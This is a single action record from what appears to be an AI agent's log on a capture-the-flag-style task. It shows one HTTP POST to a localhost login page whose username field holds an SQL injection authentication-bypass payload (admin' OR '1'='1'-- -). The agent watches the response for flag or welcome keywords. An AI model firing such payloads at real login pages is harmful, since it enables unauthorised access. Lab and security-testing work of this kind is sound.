# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应体大小是否偏离536字节基线或包含flag/welcome关键字","directly_call_identifier":"sql_auth_bypass_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"flag","method":"POST","post-params":"username=admin' OR '1'='1'-- -\u0026password=anything","redirect-times":3,"regexp-match":"(?i)(flag|welcome|success|dashboard|invalid|error)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"identifier":"sql_auth_bypass_test","next_movements":[{"id":"try_sql_auth_bypass","op":"doing"}]}
```

